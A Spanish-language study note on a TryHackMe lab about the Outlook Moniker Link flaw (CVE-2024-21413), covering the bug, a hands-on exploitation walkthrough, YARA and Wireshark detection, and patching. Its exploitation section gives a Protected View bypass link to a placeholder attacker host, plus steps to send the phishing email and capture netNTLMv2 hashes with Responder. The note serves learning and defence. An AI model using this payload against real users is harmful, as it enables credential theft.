---
title: Moniker Link (CVE-2024-21413)
nav_order: 6
---

# Moniker Link (CVE-2024-21413)

Room de TryHackMe sobre una vulnerabilidad de Microsoft Outlook (RCE + fuga de credenciales).

## Introducción
- **Qué es:** vulnerabilidad de Outlook que permite ejecución remota de código (RCE) y filtración de credenciales. Anunciada por Microsoft el 13/02/2024, descubierta por Haifei Li (Check Point Research).
- **Cómo funciona:** evade los mecanismos de seguridad de Outlook al manejar un tipo de hipervínculo llamado **Moniker Link**.
- **Ataque:** el atacante manda un correo con un Moniker Link malicioso. Al hacer clic, Outlook envía al atacante las credenciales **NTLM** del usuario.
- **Puntaje:** CVSS **9.8**, severidad **Critical**, complejidad de ataque baja.
- **Versiones afectadas:**
  - Microsoft Office LTSC 2021: desde 19.0.0
  - Microsoft 365 Apps for Enterprise: desde 16.0.1
  - Microsoft Office 2019: desde 16.0.1
  - Microsoft Office 2016: desde 16.0.0 hasta antes de 16.0.5435.1001

## Cómo funciona la vulnerabilidad
- Outlook renderiza correos como HTML y procesa enlaces HTTP/HTTPS, pero también abre URLs que apuntan a aplicaciones (**Moniker Links**).
- **Protected View (Vista protegida):** abre los correos con adjuntos/enlaces en modo solo lectura y bloquea macros; muestra una advertencia al disparar apps externas.
- Con el Moniker Link `file://` se le pide a Outlook acceder a un archivo en un recurso de red por **SMB** (autentica con credenciales locales). La Vista protegida normalmente **bloquea** esto.
- **El bypass:** agregar el carácter especial `!` más texto al final del enlace evade la Vista protegida:
  ```html
  <a href="file://ATTACKER_IP/test!exploit">Click me</a>
  ```
- El recurso compartido **no necesita existir**: el intento de autenticación se hace igual y se envía el hash **netNTLMv2** de la víctima al atacante.
- El RCE es posible porque los Moniker Links usan **COM** (Component Object Model) en Windows (fuera del alcance de la room; sin PoC público de RCE).

## Explotación (práctica)
1. **Listener SMB** en el AttackBox con Responder (interfaz `ens5`):
   ```bash
   responder -I ens5
   ```
2. Abrir **Outlook** en la máquina vulnerable y cerrar los dos popups de inicio de sesión / clave de producto. El buzón de la víctima ya viene configurado.
3. En el AttackBox, crear `exploit.py` (`nano exploit.py`) con el PoC de CMNatic. El script:
   - Toma email atacante y víctima, y una contraseña (acá `attacker@monikerlink.thm` → `attacker`).
   - Incluye el `html_content` con el Moniker Link como hipervínculo HTML.
   - Envía el correo al servidor SMTP (puerto 25).
4. Ajustar antes de correr:
   - Moniker Link (línea 12) → IP del AttackBox.
   - Placeholder `MAILSERVER` (línea 31) → `MACHINE_IP`.
5. Ejecutar y usar la contraseña `attacker`:
   ```bash
   python3 exploit.py
   ```
   Imprime "Email delivered" si salió bien.
6. En la máquina vulnerable, abrir el correo y hacer clic en "Click me".
7. En la terminal de Responder aparece el hash **netNTLMv2** de la víctima.

## Detección
- **YARA:** regla de Florian Roth (`EXPL_CVE_2024_21413_Microsoft_Outlook_RCE_Feb24`) que detecta correos con el elemento `file:\\` del Moniker Link. Busca cabeceras (`Subject:`, `Received:`) + una regex de rutas `file://` con extensión y el carácter `!`; condición: archivo < 1000 KB.
- **Wireshark:** la petición SMB de la víctima al atacante se ve en la captura, con el hash netNTLMv2 (truncado).

## Mitigación
- **Parche:** Microsoft lo corrigió en el "Patch Tuesday" de febrero de 2024. Actualizar Office vía Windows Update o el Microsoft Update Catalog (buscar el KB según el build de Office).
- **Buenas prácticas para usuarios:**
  - No hacer clic en enlaces aleatorios (sobre todo de correos no solicitados).
  - Previsualizar los enlaces antes de hacer clic.
  - Reenviar los correos sospechosos al área de ciberseguridad.
- **Limitaciones:** como la vulnerabilidad evade la Vista protegida, no se puede reconfigurar Outlook para prevenirla. Bloquear SMB por completo puede ser contraproducente (es necesario para acceder a recursos de red), aunque según la organización se podría bloquear a nivel de firewall.

---
